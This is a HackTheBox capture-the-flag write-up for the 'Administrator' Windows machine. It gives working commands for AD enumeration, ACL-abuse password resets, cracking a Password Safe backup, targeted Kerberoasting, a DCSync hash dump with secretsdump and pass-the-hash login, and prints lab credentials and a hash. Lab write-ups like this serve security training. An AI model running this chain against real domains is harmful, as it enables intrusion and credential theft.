---
description: >-
  Administrator HackTheBox Medium Windows machine writeup covering Active
  Directory enumeration, ACL abuse, credential recovery, targeted Kerberoasting,
  and DCSync.
icon: microsoft
---

# Administrator HackTheBox Writeup: AD ACL Abuse and DCSync

{% embed url="https://app.hackthebox.com/machines/Administrator" %}

{% hint style="warning" %}
**Skills:**

* Active Directory enumeration
* ACL abuse and credential recovery
* Targeted Kerberoasting and DCSync
{% endhint %}

## Administrator HackTheBox Writeup: AD ACL Abuse and DCSync

### Reconnaissance

Create a workspace and confirm the target is reachable.

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.11.52

mkdir {nmap,content,scripts,exploit}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2066).png" alt="Target connectivity"><figcaption><p>Target connectivity is confirmed.</p></figcaption></figure>

Run a full TCP port scan.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvv 10.129.11.52 -oG allPorts
```
{% endcode %}

The host exposes the following ports:

> 21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49667,49668,52016,56406,56417,56422,56425,56439

<figure><img src="../../.gitbook/assets/image (2067).png" alt="Full TCP port scan"><figcaption><p>Initial port discovery.</p></figcaption></figure>

Run service and version detection against the discovered ports.

{% code overflow="wrap" %}
```bash
nmap -sCV -p21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49667,49668,52016,56406,56417,56422,56425,56439 10.129.11.52 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2068).png" alt="Service enumeration"><figcaption><p>Service detection identifies an Active Directory environment.</p></figcaption></figure>

Add the target domain to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.11.52 administrator.htb' >> /etc/hosts
```
{% endcode %}

Validate the supplied credentials.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.52 -u 'Olivia ' -p 'ichliebedich'
```
{% endcode %}

The credentials are valid. Enumerate the domain users.

{% code overflow="wrap" %}
```bash
rpcclient -U 'Olivia%ichliebedich' 10.129.11.52 -c 'enumdomusers' | grep -oP '\\[.*?\\]' | grep -v 0x |tr -d '[]'
```
{% endcode %}

The following users are returned:

> Administrator\
> Guest\
> krbtgt\
> olivia\
> michael\
> benjamin\
> emily\
> ethan\
> alexander\
> emma

<figure><img src="../../.gitbook/assets/image (2069).png" alt="Domain user enumeration"><figcaption><p>Domain users are enumerated through RPC.</p></figcaption></figure>

Use `ldapdomaindump` to inspect domain groups. Olivia belongs to a WinRM-enabled group.

{% code overflow="wrap" %}
```bash
ldapdomaindump --user "administrator.htb"\\\"olivia" --password "ichliebedich" --outdir ldapdomaindump "10.129.11.52"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2070).png" alt="LDAP domain dump"><figcaption><p>LDAP enumeration confirms Olivia's WinRM access.</p></figcaption></figure>

Connect as Olivia.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.52 -u 'Olivia' -p 'ichliebedich'
```
{% endcode %}

No useful files are immediately available. Collect BloodHound data instead.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'Olivia' -p 'ichliebedich' -d administrator.htb -dc dc.administrator.htb -ns 10.129.11.52 -c All --zip
```
{% endcode %}

BloodHound shows that Olivia has `GenericAll` over Michael.

<figure><img src="../../.gitbook/assets/image (2071).png" alt="Olivia GenericAll over Michael"><figcaption><p>Olivia controls Michael through a GenericAll ACL.</p></figcaption></figure>

### ACL abuse: Olivia to Michael

Reset Michael's password.

{% code overflow="wrap" %}
```powershell
Set-ADAccountPassword -Identity "Michael" -NewPassword (ConvertTo-SecureString "NewPassword123" -AsPlainText -Force)
```
{% endcode %}

Confirm that the new credentials work.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.52 -u 'michael' -p 'NewPassword123'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2047).png" alt="Michael credentials validated"><figcaption><p>Michael's password change succeeds.</p></figcaption></figure>

Michael can force a password change for Benjamin.

<figure><img src="../../.gitbook/assets/image (2048).png" alt="Michael ACL over Benjamin"><figcaption><p>Michael controls Benjamin's password.</p></figcaption></figure>

### ACL abuse: Michael to Benjamin

Import PowerView.

[https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/refs/heads/master/Recon/PowerView.ps1](https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/refs/heads/master/Recon/PowerView.ps1)

Connect as Michael and load the module.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.52 -u 'michael' -p 'NewPassword123!'
```
{% endcode %}

{% code overflow="wrap" %}
```powershell
Import-Module .\PowerView.ps1
```
{% endcode %}

Change Benjamin's password.

{% code overflow="wrap" %}
```powershell
Set-DomainUserPassword -Identity "Benjamin" -AccountPassword "NewSecurePassword123"
```
{% endcode %}

{% code overflow="wrap" %}
```bash
net rpc password "Benjamin" "newP@ssword2022" -U "administrator.htb"/"michael%NewPassword123" -S "dc.administrator.htb"
```
{% endcode %}

Validate Benjamin's credentials.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.52 -u 'Benjamin' -p 'newP@ssword2022'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2049).png" alt="Benjamin credentials validated"><figcaption><p>Benjamin's credentials authenticate successfully.</p></figcaption></figure>

Benjamin belongs to `Share Moderators`.

<figure><img src="../../.gitbook/assets/image (2050).png" alt="Benjamin Share Moderators group"><figcaption><p>Benjamin has FTP access through Share Moderators.</p></figcaption></figure>

### FTP and Password Safe

Connect through FTP.

{% code overflow="wrap" %}
```bash
ftp [benjamin@10.129.11.52](mailto:benjamin@10.129.11.52)
```
{% endcode %}

The FTP share contains `Backup.psafe3`. Download it.

{% code overflow="wrap" %}
```bash
get Backup.psafe3
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2051).png" alt="Backup.psafe3 download"><figcaption><p>The Password Safe backup is downloaded.</p></figcaption></figure>

Convert the Password Safe file to a crackable hash.

{% code overflow="wrap" %}
```bash
pwsafe2john.py Backup.psafe3 > hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2056).png" alt="Password Safe hash"><figcaption><p>The backup is converted to a hash.</p></figcaption></figure>

Crack the hash.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The password is `tekieromucho`.

<figure><img src="../../.gitbook/assets/image (2057).png" alt="Password Safe password cracked"><figcaption><p>The Password Safe password is recovered.</p></figcaption></figure>

Open the backup with Password Safe. It contains these credentials:

{% code overflow="wrap" %}
```
Alexander:UrkIbagoxMyUGw0aPlj9B0AXSea4Sw

Emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb

Emma:WwANQWnmJnGV07WQN8bMS7FMAbjNur
```
{% endcode %}

Check which credentials authenticate successfully.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.52 -u users.txt -p passwords --continue-on-success
```
{% endcode %}

Emily's credentials are valid.

<figure><img src="../../.gitbook/assets/image (2058).png" alt="Emily credentials validated"><figcaption><p>Emily authenticates successfully.</p></figcaption></figure>

### User access: Emily

Connect as Emily and retrieve the user flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.52 -u emily -p UXLCI5iETUsIBoFVTj8yQFKoHjXmb
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2059).png" alt="Emily user flag"><figcaption><p>Emily access provides the user flag.</p></figcaption></figure>

BloodHound shows that Emily has `GenericWrite` over Ethan.

<figure><img src="../../.gitbook/assets/image (2060).png" alt="Emily GenericWrite over Ethan"><figcaption><p>Emily can modify Ethan's account.</p></figcaption></figure>

### Targeted Kerberoasting: Emily to Ethan

Synchronize the local time with the target.

{% code overflow="wrap" %}
```bash
faketime "$(rdate -n 10.129.11.52 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh           
```
{% endcode %}

Request Ethan's Kerberos ticket hash.

{% code overflow="wrap" %}
```bash
targetedKerberoast.py -v -d "10.129.11.52" -u "Emily"  -p "UXLCI5iETUsIBoFVTj8yQFKoHjXmb"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2061).png" alt="Ethan Kerberoast hash"><figcaption><p>The targeted Kerberoast returns Ethan's hash.</p></figcaption></figure>

Crack the hash.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The credentials are:

* Username: `ethan`
* Password: `limpbizkit`

<figure><img src="../../.gitbook/assets/image (2062).png" alt="Ethan password cracked"><figcaption><p>Ethan's password is recovered.</p></figcaption></figure>

### DCSync and Administrator access

Ethan has DCSync rights over the domain controller.

<figure><img src="../../.gitbook/assets/image (2063).png" alt="Ethan DCSync rights"><figcaption><p>Ethan has replication permissions.</p></figcaption></figure>

Dump the domain hashes.

{% code overflow="wrap" %}
```bash
secretsdump administrator.htb/ethan:limpbizkit@10.129.11.52
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2064).png" alt="DCSync hash dump"><figcaption><p>DCSync returns the domain hashes.</p></figcaption></figure>

Connect as Administrator with the recovered hash.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.52 -u Administrator -H '3dc553ce4b9fd20bd016e098d2d2fd2e'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2065).png" alt="Administrator root flag"><figcaption><p>Administrator access provides the root flag.</p></figcaption></figure>
